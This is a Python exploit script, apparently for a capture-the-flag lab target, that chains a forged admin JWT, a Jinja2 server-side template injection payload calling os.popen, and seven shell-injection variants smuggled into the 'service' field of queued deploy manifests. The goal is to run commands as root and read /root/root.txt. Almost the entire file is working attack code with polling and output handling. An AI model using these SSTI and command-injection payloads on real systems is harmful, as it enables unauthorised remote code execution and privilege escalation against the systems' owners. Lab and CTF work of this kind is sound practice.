#!/usr/bin/env python3
"""Flag-2 chain v5: test command injection in the ink-deployer `restart` action.
Queue several single-action manifests (so one failing doesn't abort others),
each with a different shell-injection variant in `service`, writing a unique
root-owned marker. Then read whichever landed -> confirms RCE as root."""
import json, time, base64, importlib.util
spec = importlib.util.spec_from_file_location("mfetch", "mfetch.py")
mf = importlib.util.module_from_spec(spec); spec.loader.exec_module(mf)
H = "app.journal.secdojo"; FORGED = open("forged_admin.jwt").read().strip()

def ssti(cmd):
    body = json.dumps({"template": "{{ cycler.__init__.__globals__.os.popen(c).read() }}", "context": {"c": cmd}})
    _, b = mf.http("POST", "/admin/template/preview", H,
                   {"Authorization": "Bearer " + FORGED, "Content-Type": "application/json"}, body)
    try: return json.loads(b).get("rendered", b.decode("latin1"))
    except Exception: return b.decode("latin1")

D = "/opt/inkdrop/deploy"
# marker -> service payload (the command exfils id + /root/root.txt to a readable marker)
PAY = {
 "a": f'nginx; id > {D}/mk_a 2>&1; cat /root/root.txt >> {D}/mk_a 2>&1',
 "b": f'nginx && id > {D}/mk_b 2>&1; cat /root/root.txt >> {D}/mk_b 2>&1',
 "c": f'nginx | tee {D}/mk_c; id > {D}/mk_c 2>&1; cat /root/root.txt >> {D}/mk_c 2>&1',
 "d": f'$(id > {D}/mk_d 2>&1; cat /root/root.txt >> {D}/mk_d 2>&1)',
 "e": f'`id > {D}/mk_e 2>&1; cat /root/root.txt >> {D}/mk_e 2>&1`',
 "f": f'nginx\nid > {D}/mk_f 2>&1; cat /root/root.txt >> {D}/mk_f 2>&1',
 "g": f'inkdrop; id > {D}/mk_g 2>&1; cat /root/root.txt >> {D}/mk_g 2>&1',
}
def yaml_manifest(name, svc):
    sj = json.dumps(svc)  # JSON double-quoted scalar is valid YAML and handles \n, ;, $, `, etc.
    return f'name: "r_{name}"\nversion: "1.0.0"\nactions:\n  - type: restart\n    service: {sj}\n'

print("[*] queueing restart-injection manifests")
for k, svc in PAY.items():
    man = base64.b64encode(yaml_manifest(k, svc).encode()).decode()
    ssti(f"echo {man} | base64 -d > {D}/queue/r_{k}.yaml")
print(ssti(f"ls {D}/queue"))

flag = None
for i in range(13):
    time.sleep(10)
    out = ssti(f"for m in {D}/mk_*; do echo \"## $m\"; cat \"$m\" 2>/dev/null; done 2>/dev/null")
    if out.strip():
        print(f"  t+{(i+1)*10}s MARKERS:\n{out.strip()[:400]}")
    else:
        print(f"  t+{(i+1)*10}s: no markers yet")
    if "flag_" in out:
        flag = out; break
    if i == 8:
        print("   log:", ssti("tail -8 /var/log/ink-deployer.log 2>&1").strip())

print("\n===== RESULT =====")
if flag:
    print(flag.strip())
else:
    print("no injection landed; log:")
    print(ssti("tail -10 /var/log/ink-deployer.log 2>&1"))
